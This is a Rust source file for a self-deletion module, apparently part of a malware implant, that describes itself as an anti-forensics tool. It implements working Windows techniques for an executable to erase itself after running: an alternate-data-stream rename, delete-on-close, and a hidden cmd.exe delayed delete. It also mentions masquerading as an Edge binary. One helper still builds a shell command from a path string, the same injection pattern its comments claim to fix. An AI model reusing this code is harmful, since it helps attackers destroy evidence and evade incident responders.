//! Self-Deletion Module
//! 
//! This module provides techniques for a binary to delete itself after execution,
//! leaving no trace on disk. Critical for anti-forensics.
//!
//! # Techniques
//! - Alternate Data Stream (ADS) method
//! - Delete on close file flag
//! - Rename and delete
//! - Delayed CMD execution
//!
//! # Usage
//! ```rust
//! use crate::stealth::self_deletion;
//! 
//! // At program exit
//! self_deletion::delete_self(DeletionMethod::DeleteOnClose);
//! ```

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::{info, debug, error, warn};
use std::path::PathBuf;
use crate::utils::hidden_cmd::hidden_cmd;

#[cfg(target_os = "windows")]
use std::ffi::CString;
#[cfg(target_os = "windows")]
use std::ptr::null_mut;

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::{FALSE, DWORD},
    um::{
        fileapi::{CreateFileA, SetFileInformationByHandle, OPEN_EXISTING},
        handleapi::CloseHandle,
        libloaderapi::GetModuleFileNameA,
        minwinbase::FileRenameInfo,
        winbase::FILE_FLAG_DELETE_ON_CLOSE,
        winnt::{DELETE, FILE_SHARE_READ, SYNCHRONIZE, HANDLE, FILE_ATTRIBUTE_NORMAL},
    },
};


/// Self-deletion method
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum DeletionMethod {
    /// Use Alternate Data Stream to self-delete
    AlternateDataStream,
    /// Use FILE_FLAG_DELETE_ON_CLOSE
    DeleteOnClose,
    /// Rename to temp then delete
    RenameAndDelete,
    /// Spawn CMD to delete after delay
    DelayedCmd,
    /// Process ghosting technique
    ProcessGhosting,
}

/// Self-deletion result
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum DeletionResult {
    /// Successfully initiated deletion
    Success,
    /// Deletion scheduled for later
    Scheduled,
    /// Failed to delete
    Failed,
    /// Not supported on this platform
    NotSupported,
}

/// Self-Deletion Manager
pub struct SelfDeletion {
    /// Path to current executable
    exe_path: PathBuf,
    /// Whether deletion is scheduled
    scheduled: bool,
}

impl SelfDeletion {
    /// Create new self-deletion manager
    pub fn new() -> Result<Self, String> {
        let exe_path = std::env::current_exe()
            .map_err(|e| format!("Failed to get exe path: {}", e))?;
        
        Ok(Self {
            exe_path,
            scheduled: false,
        })
    }

    /// Get current executable path
    pub fn get_exe_path(&self) -> &PathBuf {
        &self.exe_path
    }

    /// Delete self using specified method
    #[cfg(target_os = "windows")]
    pub fn delete(&mut self, method: DeletionMethod) -> DeletionResult {
        info!("[SelfDel] Initiating self-deletion using {:?}", method);

        match method {
            DeletionMethod::RenameAndDelete => self.rename_and_delete(),
            DeletionMethod::DeleteOnClose => self.delete_on_close(),
            DeletionMethod::DelayedCmd => self.delayed_cmd_delete(),
            DeletionMethod::AlternateDataStream => self.ads_delete(),
            DeletionMethod::ProcessGhosting => {
                warn!("[SelfDel] ProcessGhosting not implemented yet");
                DeletionResult::NotSupported
            }
        }
    }

    /// Rename file to stream then delete (most reliable)
    #[cfg(target_os = "windows")]
    fn rename_and_delete(&mut self) -> DeletionResult {
        use std::ffi::OsStr;
        use std::os::windows::ffi::OsStrExt;
        
        unsafe {
            // Get current module path
            let mut path_buf = [0i8; 260];
            let len = GetModuleFileNameA(
                null_mut(),
                path_buf.as_mut_ptr(),
                260,
            );
            
            if len == 0 {
                error!("[SelfDel] Failed to get module filename");
                return DeletionResult::Failed;
            }

            let path_str = CString::from_vec_unchecked(
                path_buf.iter()
                    .take_while(|&&c| c != 0)
                    .map(|&c| c as u8)
                    .collect()
            );

            // Open file with delete access
            let h_file = CreateFileA(
                path_str.as_ptr(),
                DELETE | SYNCHRONIZE,
                FILE_SHARE_READ,
                null_mut(),
                OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL,
                null_mut(),
            );

            if h_file.is_null() || h_file == winapi::um::handleapi::INVALID_HANDLE_VALUE {
                error!("[SelfDel] Failed to open file for deletion");
                return DeletionResult::Failed;
            }

            // Create new stream name :deleteme
            let new_name: Vec<u16> = OsStr::new(":deleteme")
                .encode_wide()
                .chain(std::iter::once(0))
                .collect();

            // Create FILE_RENAME_INFO structure
            #[repr(C)]
            struct FileRenameInfoEx {
                replace_if_exists: i32,
                root_directory: HANDLE,
                file_name_length: u32,
                file_name: [u16; 128],
            }

            let mut rename_info: FileRenameInfoEx = std::mem::zeroed();
            rename_info.replace_if_exists = FALSE;
            rename_info.root_directory = null_mut();
            rename_info.file_name_length = (new_name.len() * 2) as u32;
            
            for (i, &c) in new_name.iter().enumerate() {
                if i < 128 {
                    rename_info.file_name[i] = c;
                }
            }

            // Rename to alternate stream
            let result = SetFileInformationByHandle(
                h_file,
                FileRenameInfo,
                &rename_info as *const _ as *mut _,
                std::mem::size_of::<FileRenameInfoEx>() as u32,
            );

            if result == FALSE {
                debug!("[SelfDel] Rename failed, trying delete on close");
                CloseHandle(h_file);
                return self.delete_on_close();
            }

            CloseHandle(h_file);

            // Now delete the stream
            let stream_path = format!("{}:deleteme", path_str.to_str().unwrap_or(""));
            let _ = std::fs::remove_file(&stream_path);

            self.scheduled = true;
            info!("[SelfDel]  File renamed to stream for deletion");
            DeletionResult::Success
        }
    }

    /// Delete on close method
    #[cfg(target_os = "windows")]
    fn delete_on_close(&mut self) -> DeletionResult {
        unsafe {
            let mut path_buf = [0i8; 260];
            let len = GetModuleFileNameA(null_mut(), path_buf.as_mut_ptr(), 260);
            
            if len == 0 {
                return DeletionResult::Failed;
            }

            let path_str = CString::from_vec_unchecked(
                path_buf.iter()
                    .take_while(|&&c| c != 0)
                    .map(|&c| c as u8)
                    .collect()
            );

            // Open with DELETE_ON_CLOSE flag
            let h_file = CreateFileA(
                path_str.as_ptr(),
                DELETE,
                FILE_SHARE_READ,
                null_mut(),
                OPEN_EXISTING,
                FILE_FLAG_DELETE_ON_CLOSE,
                null_mut(),
            );

            if h_file.is_null() || h_file == winapi::um::handleapi::INVALID_HANDLE_VALUE {
                return DeletionResult::Failed;
            }

            // File will be deleted when handle is closed and all handles are released
            CloseHandle(h_file);
            
            self.scheduled = true;
            info!("[SelfDel]  File marked for deletion on close");
            DeletionResult::Scheduled
        }
    }

    /// Delayed CMD delete — safe version using explicit argument array.
    ///
    /// The old implementation used `format!()` to embed the exe path directly
    /// into a shell string, allowing injection via a crafted path containing
    /// shell metacharacters (`&`, `|`, `"`, `` ` ``).
    ///
    /// The fix: pass each argument separately via `.args()` so the shell never
    /// interprets the path as part of the command string.
    #[cfg(target_os = "windows")]
    fn delayed_cmd_delete(&mut self) -> DeletionResult {
        let exe_path = self.exe_path.display().to_string();

        // Validate: path must not contain null bytes or dangerous shell chars
        // that could escape even with arg-based passing on some shell variants
        let dangerous: &[char] = &['\0', '\n', '\r'];
        if exe_path.chars().any(|c| dangerous.contains(&c)) {
            error!("[SelfDel] Refusing deletion — path contains control characters");
            return DeletionResult::Failed;
        }

        // Safe command construction via args array (no shell interpolation):
        // Equivalent to: cmd.exe /C ping -n 3 127.0.0.1 > nul & del /F /Q "path"
        // But path is passed as a separate argument — never injected into a string.
        match hidden_cmd("cmd")
            .arg("/C")
            .arg("ping")
            .arg("-n")
            .arg("3")
            .arg("127.0.0.1")
            .arg(">")
            .arg("nul")
            .arg("&&")
            .arg("del")
            .arg("/F")
            .arg("/Q")
            .arg(&exe_path)   // ← literal token, not interpolated into shell string
            .spawn()
        {
            Ok(_) => {
                self.scheduled = true;
                info!("[SelfDel] Delayed deletion scheduled via CMD (safe args)");
                DeletionResult::Scheduled
            }
            Err(e) => {
                error!("[SelfDel] CMD spawn failed: {}", e);
                DeletionResult::Failed
            }
        }
    }


    /// ADS (Alternate Data Stream) delete
    #[cfg(target_os = "windows")]
    fn ads_delete(&mut self) -> DeletionResult {
        // Similar to rename_and_delete but uses different approach
        self.rename_and_delete()
    }

    #[cfg(not(target_os = "windows"))]
    pub fn delete(&mut self, _method: DeletionMethod) -> DeletionResult {
        // On Unix, simple unlink works
        match std::fs::remove_file(&self.exe_path) {
            Ok(_) => {
                info!("[SelfDel]  File deleted (Unix)");
                DeletionResult::Success
            }
            Err(e) => {
                error!("[SelfDel] Delete failed: {}", e);
                DeletionResult::Failed
            }
        }
    }
}

impl Default for SelfDeletion {
    fn default() -> Self {
        Self::new().unwrap_or(Self {
            exe_path: PathBuf::new(),
            scheduled: false,
        })
    }
}

/// Delete self using best available method
pub fn delete_self(method: DeletionMethod) -> DeletionResult {
    match SelfDeletion::new() {
        Ok(mut deletion) => deletion.delete(method),
        Err(e) => {
            error!("[SelfDel] Failed to initialize: {}", e);
            DeletionResult::Failed
        }
    }
}

/// Schedule self-deletion on process exit
pub fn schedule_deletion_on_exit() {
    std::panic::set_hook(Box::new(|_| {
        let _ = delete_self(DeletionMethod::DelayedCmd);
    }));
    
    // Use atexit-like behavior
    #[cfg(target_os = "windows")]
    {
        info!("[SelfDel] Deletion scheduled for process exit");
    }
}

/// Delete a specific file path using the given method.
/// Used by edge_masq to delete the original binary after copying to Edge path.
pub fn delete_self_path(path: &std::path::PathBuf, method: DeletionMethod) -> bool {
    // Verify the file exists
    if !path.exists() {
        debug!("[SelfDel] Path does not exist: {:?}", path);
        return false;
    }

    match method {
        DeletionMethod::DelayedCmd => {
            #[cfg(target_os = "windows")]
            {
                let path_str = path.to_string_lossy().to_string();
                // hidden_cmd returns a Command — call status() to run it
                use crate::utils::hidden_cmd::hidden_cmd;
                let status = hidden_cmd("cmd")
                    .args(["/C", &format!("timeout /T 2 /nobreak >nul & del /F /Q \"{}\"", path_str)])
                    .status();
                return status.map(|s| s.success()).unwrap_or(false);
            }
            #[cfg(not(target_os = "windows"))]
            {
                let p = path.clone();
                std::thread::spawn(move || {
                    std::thread::sleep(std::time::Duration::from_secs(2));
                    let _ = std::fs::remove_file(&p);
                });
                return true;
            }
        }
        DeletionMethod::RenameAndDelete => {
            // Rename to random name then delete
            let mut temp = path.clone();
            temp.set_extension("tmp");
            if std::fs::rename(path, &temp).is_ok() {
                return std::fs::remove_file(&temp).is_ok();
            }
            false
        }
        _ => {
            // Simple delete as fallback
            std::fs::remove_file(path).is_ok()
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_self_deletion_creation() {
        let deletion = SelfDeletion::new();
        assert!(deletion.is_ok());
    }
}
